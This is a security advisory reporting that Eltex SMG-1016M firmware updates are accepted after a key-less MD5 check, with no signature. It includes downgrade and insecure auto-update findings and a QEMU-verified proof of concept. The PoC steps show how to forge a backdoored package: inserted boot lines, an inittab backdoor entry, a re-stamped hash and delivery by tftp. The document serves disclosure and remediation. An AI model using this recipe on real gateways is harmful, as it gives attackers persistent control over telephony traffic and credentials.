# Eltex SMG-1016M — firmware update packages are trusted after a key-less MD5 check only (no signature verification)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-345 (Insufficient Verification of Data Authenticity) |
| CVSS 3.1 | 7.5 `CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `smg1016m_firmware_3.20.5.4900.bin` (version 3.20.5, build 3.20.5.4900, 2023-03-03) |
| SHA-256 | `df9634c82f34836cf55caf414e59d973250363bc3a37bc2dea2c77c01013a52e` |
| Vendor | Eltex |
| Firmware ID | B02-21 |
| Report date | 2026-12-29 |

## Summary

The SMG-1016M firmware update package is `gzip(tar)` holding an `image/` directory. The device
installer `/usr/local/scripts/test_firmware` accepts a package when `image/image.hash` — a plain
`md5sum` output that travels *inside the same package* — equals the MD5 of the other files in
`image/`. There is no signature, no key and no vendor identity anywhere in the update chain, so
anyone who can supply a package can make it pass the check, after which the kernel and root
filesystem image are written to NAND and the device reboots into attacker code. Every entry point
(Web upload `/services/firmware`, CLI `firmware update …`, the `networkd` auto-update client over
TFTP/FTP/HTTP or `wget --no-check-certificate`, with the server taken from DHCP options 66/67/43)
ends in the same script. The version gate cannot refuse a release either, so old firmware can be
replayed. In QEMU full-system emulation the vendor scripts, unmodified, fetched an attacker-built
package (backdoored root filesystem and boot script, version string `1.0.0`, re-stamped `image.hash`)
with `get_firmware tftp` and installed it: `Hash correct … Firmware installed / Please reboot`, exit code 0.

## Vulnerability Details

**Package layout** (`gzip -dc … | tar -tvf`): `./image/{buildinfo,image.hash,smg1016m_fs,smg1016m_fs_upd,smg1016m_initrd,smg1016m_kernel,version}`.
`image.hash` is the 36-byte string `b38cfa4b8a13e98d63df83a4e5f0dcf5  -` — the output format of
`md5sum` reading stdin. Recomputing `cat buildinfo smg1016m_fs smg1016m_fs_upd smg1016m_initrd
smg1016m_kernel version | md5sum` in the unpacked vendor image gives exactly this value.

**Root cause — the only check is a self-referential MD5.** `image/smg1016m_initrd` is
`gzip → ext2` (85,737,472 bytes); the installer lives at `/usr/local/scripts/test_firmware`
inside it (sha256 `255f2011cb4acc9cd895f400c6d7a116f194469a41a6ed42c6fab511d40dc003`). After
`tar -xzf /tmp/firmware/firmware.tar.gz` (L149) it moves `image.hash` out of the directory and
compares it with the MD5 of everything that is left:

![image](image/1.png)

`F1` and `F2` both come from the attacker-controlled package. Neither `test_firmware` nor
`get_firmware` contains any `openssl`, `gpg`, RSA or certificate call (the only hash-related token
in `/usr/local/scripts/*` is `md5sum` at L177). The RSA code that exists elsewhere in the firmware
(`cfgmngr`: `RSA_public_decrypt`, three embedded RSA-1024 public keys) is used for licence files
only; `webspp` uses `openssl` only to create/inspect the web server certificate.

**What happens once the MD5 matches.** Lines 189-246 write whatever passed: `flash_eraseall` +
`nandwrite` of `smg1016m_kernel` to `/dev/mtd4` and of `smg1016m_initrd` to `/dev/mtd5` (with a
read-back `cmp` that protects against write errors, not against forgery), then
`tar -xzf smg1016m_fs -C /tmp` and `tar -xzf smg1016m_fs_upd -C /tmp` into the application
partitions (`/tmp/fs`, `/tmp/fs_upd`), finally `Firmware installed / Please reboot`. At the next
boot `etc/rc.d/rc.params` runs `/tmp/fs/install`, which copies the application binaries into place.

![image](image/2.png)

**Entry points that all feed this script (none adds authentication of the package):**

* `/usr/local/scripts/get_firmware` (sha256 `63d7b7a9c5cd704773588f652876db19a439ba91608a7aec9a6f464944011f86`):
  `tftp` (L77-97, BusyBox `tftp -g -r`), `ftp` (L99-119, `ftpget`), `http` (L121-150, `wget`), `scp`, `usb`;
  every mode calls `test_firmware_common` (L25-34) → `/usr/local/scripts/test_firmware`.
* CLI: `usr/bin/smg/xml/root-view.xml` L140/151/168/185/193/201/216/231 — `firmware update[_and_reboot]
  tftp|ftp|usb|http` → `/usr/local/scripts/get_firmware <proto> … [&& reboot -f]`.
* Web: `webspp` strings `firmwareView::afterSubmit`, `/services/firmware`, `/tmp/firmware/firmware.tar.gz`,
  `/usr/local/scripts/test_firmware backup`, `/usr/local/scripts/test_firmware`, `reboot`.
* Auto-update client `networkd` (`etc/inittab` P9): command strings `/usr/local/scripts/get_firmware tftp %s %s`,
  `/usr/local/scripts/get_firmware ftp %s %s %s %s`, `wget %s http://%s/%s -O /tmp/firmware/firmware.tar.gz`,
  `wget %s --no-check-certificate https://%s/%s -O /tmp/firmware/firmware.tar.gz`, `tftp -gr %s -l /tmp/manifests/%s %s`,
  manifest `SMG1016M.manifest` (`version %s file %s mode %s`, unsigned), `catch DHCP 66/67/43 options: server '%s', bootfile '%s', ecs '%s'`,
  `update by DHCP`, `----> reboot <----`.

**Downgrade is never refused.** `check_firmware_version` (L75-135) compares a hard-coded `V1=15`
with `V2`, and `V2` is 15 for every version string that does not start with `rc`; `15 -gt 15` is
always false. In the install run the "lower" branch (L97-109) does not exit either, it only
restores configuration files and continues; only the `backup` pre-check can stop a *lower rc*
build. On this SMG-1016M build the whole function is skipped as well whenever `/usr/bin/sbc`,
`/usr/bin/msr` or `/usr/bin/sigtran` exists (L189-191).

![image](image/3.png)

**Attacker model / preconditions.** No credentials are needed when the device obtains firmware
from the network: the auto-update client (enabled with `autoupdate set enable on`; the factory
`cfg.yaml` carries no auto-update section) downloads over plain TFTP/FTP/HTTP, or over HTTPS with
certificate checking disabled, and takes the server/bootfile from DHCP — a rogue DHCP server or an
on-path attacker on the same segment can serve any package. An administrator who is tricked into
installing a third-party or old package is in the same position, because the device cannot tell a
genuine Eltex package from a forged one.

## Proof of Concept

Scripts: `poc/emu/emu_poc.py` (unpack / forge / build / run), `poc/emu/guest/*`, notes in `poc/README.md`.

1. `gzip -dc smg1016m_firmware_3.20.5.4900.bin | tar -xf -` → `image/`.
2. Change payload: insert lines into `./fs/install` of `smg1016m_fs` (run at every boot by `rc.params`):
   ```sh
   # --- begin attacker-inserted lines (PoC, not vendor code) ---
   echo "[PoC] attacker-controlled line in fs/install executed at boot" > /tmp/poc_marker
   # --- end attacker-inserted lines ---
   ```
   and, inside the initrd ext2 (`debugfs -w`), add `/etc/rc.d/poc_backdoor.sh` plus the `inittab` entry `P0:2345:once:/etc/rc.d/poc_backdoor.sh`. Set `version` to `1.0.0`.
3. Re-stamp the only protection: `cd image && ls | grep -v '^image.hash$' | sort | xargs cat | md5sum > image.hash`
   → `44169a7ef0a522d5d7e19747321b4ecc  -` for the package used in the emulated run (vendor value `b38cfa4b…`; the value differs per rebuild because the gzip/tar headers carry timestamps).
4. `tar -czf poc_firmware.tar.gz image` — same container as the vendor package.
5. Deliver it: `firmware update tftp poc_firmware.tar.gz <attacker-ip>`, Web upload to `/services/firmware`,
   or host it where the auto-update client looks (DHCP option 66/67, manifest `SMG1016M.manifest`).

The result of steps 2-5, executed by the vendor software in QEMU, is shown in the next section.

## Emulation Verification

**Level 1 — full-system QEMU, confirmed** (final run 2026-12-29 03:00, logs in `emulation_evidence/glm_run/`).
The vendor root filesystem from `image/smg1016m_initrd` (BusyBox 1.18.5, glibc 2.8,
`/usr/local/scripts/*`) was packed as an initramfs and booted with
`qemu-system-arm -M virt -cpu cortex-a15 -accel tcg -smp 2 -m 1G` and the Debian
`vmlinuz-6.1.0-50-armmp` kernel: the vendor 2.6.22.18 kernel targets a Feroceon MV78XX0 board that
QEMU does not model, and `emu_boot_probe.py` cannot profile this rootfs
(`ValueError: UCI package name 'cfg.yaml' is not addressable on the uci bus`). An earlier
bring-up kept in `emulation_evidence/` booted the complete vendor SysV init to runlevel 3 with the
`webspp` login page on TCP 80/443. Networking is QEMU user mode with `restrict=on`; its built-in
TFTP server plays the attacker's update server (192.168.1.1).

```sh
qemu-system-arm -M virt -cpu cortex-a15 -accel tcg -smp 2 -m 1G -nodefaults -display none \
  -monitor none -no-reboot -kernel ~/datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp \
  -initrd boot.cpio.gz -append "console=ttyAMA0,115200 rdinit=/lab/init loglevel=4 panic=-1" \
  -netdev user,id=n0,restrict=on,net=192.168.1.0/24,host=192.168.1.1,tftp=<attacker dir> \
  -device virtio-net-device,netdev=n0 -serial file:console.log      # poc/emu/emu_poc.py run
```

The scripts under test are the vendor's unmodified files: the guest prints their sha256
(`test_firmware` `255f2011…dc003`, `get_firmware` `63d7b7a9…11f86`), equal to the files extracted
from the firmware. Lab additions, stated explicitly: a lab `init`/driver instead of SysV init,
`mknod /dev/smg1016m c 231 0` (the script only tests that the node exists), and file-backed
stand-ins for `/usr/sbin/flash_eraseall|nandwrite|nanddump` because QEMU `virt` has no NAND flash
(`test_firmware` calls them by absolute path; the vendor's own read-back `cmp` runs against them).
The attacker package `poc_firmware.tar.gz` (sha256 `570716a2…ce4fd`) is the one from steps 2-4 above.

| Test | Command run in the guest | Observed |
|---|---|---|
| A | `get_firmware tftp poc_firmware.tar.gz 192.168.1.1` | `Firmware downloaded. Testing...` → `Hash correct` → `Save uImage` / `Save Ramdisk` / `Save Filesystem` / `Save Filesystem-upd` → `Firmware installed`, `Please reboot`, exit code 0 |
| B | `test_firmware` on the staged package | same output, exit code 0; `/tmp/fs/install` now holds the attacker lines 19-21; the image handed to `nandwrite` for `/dev/mtd5` (sha256 `d9f99a7f…`) contains `P0:2345:once:/etc/rc.d/poc_backdoor.sh` and the backdoor script |
| C | `cd /tmp/fs && sh ./install` (what `rc.params` runs at boot) | exit code 0; `/tmp/poc_marker` = `[PoC] attacker-controlled line in fs/install executed at boot` |
| D | same package with the vendor's original `image.hash` | `Bad Hash`, exit code 3 |
| E | `test_firmware backup`, package version `1.0.0` < `3.20.5` | `New firmware Version is greater or equal then current.`, exit code 0 |
| F | genuine vendor package | `Hash correct` … `Firmware installed` (baseline) |

![image](image/4_emulation.png)

![image](image/5_emulation.png)

| Static conclusion | Emulation |
|---|---|
| `image.hash` is a key-less MD5 of the other files (L175-179) | Confirmed: forged package → `Hash correct`; same package with the vendor hash → `Bad Hash` |
| Accepted kernel/initrd are written, app partition unpacked (L193-246) | Confirmed up to the `nandwrite` / `tar` calls; the physical NAND programming is not emulated |
| Version gate never refuses a release (L75-113) | Confirmed: version `1.0.0` passes the `backup` pre-check |
| `get_firmware tftp` feeds `test_firmware` (L25-34, L77-97) | Confirmed, with network delivery over TFTP |

Not verified: persistence across a real reboot, the Web upload (`/services/firmware`) and the
`networkd` DHCP-triggered path end-to-end, the vendor kernel. The line `df: /tmp: can't find mount
point` comes from L153 of the vendor script and is harmless (`/tmp` is a tmpfs mount on the
device, a plain directory in the lab).

### Verification notes

Re-checked against the firmware file (sha256 `df9634c8…3a52e`): package layout, `image.hash`
content and MD5 recomputation, `test_firmware` L75-135 / L149 / L165-180 / L189-246,
`get_firmware` modes and `test_firmware_common` (L25-34), `root-view.xml` L140-231, `webspp` and
`networkd` strings, `/usr/local/version` = `3.20.5`. The original analysis
(`state/batch_02_reports/B02-21/report.md`) is consistent with all of this. Additions: in the
install run the "lower version" branch (L97-109) restores configuration files and continues, so
even a lower `rc` build is installed — only the `backup` pre-check can refuse it; and
`[ "$RES" > 0 ]` at L151 is a redirection rather than a test, so the `df` probe runs after every
unpack (the `df:` line in the transcript; not security relevant). The analysis verdict is
`NO_VERIFY` with `keep=false`; this report covers its issues 1-3.

## Impact

Accepting an unsigned package means the attacker controls the kernel, the root filesystem image
and every application binary after the next reboot: persistent code execution with full privileges
on the gateway (SIP/RTP traffic, credentials and call data can be read or altered), silent
re-flashing with an older release to re-open since-fixed vulnerabilities, or a bricked device.
No user interaction and — where the auto-update client is used — no credentials are required.

## Suggested Remediation

1. Sign the update package (e.g. an Ed25519/RSA-2048+ signature over a SHA-256 manifest of all
   `image/` files) and verify it in `test_firmware` with a public key stored in the device before
   anything is written to NAND; remove the MD5-only `image.hash` check.
2. Make the auto-update client fetch over TLS with certificate validation (drop
   `--no-check-certificate`) and do not take the firmware server from unauthenticated DHCP options.
3. Keep the real current version and refuse packages below it (anti-downgrade), also for `rc` builds
   and when the `backup` pre-check is not used.

## References

- Firmware URL: https://data.nag.wiki/Eltex/IP-%D1%88%D0%BB%D1%8E%D0%B7%D1%8B/SMG-1016M/%D0%9F%D0%9E/smg1016m_firmware_3.20.5.4900.bin
- Firmware ID: B02-21 (analysis: `state/batch_02_reports/B02-21/report.md`, verdict `NO_VERIFY`)
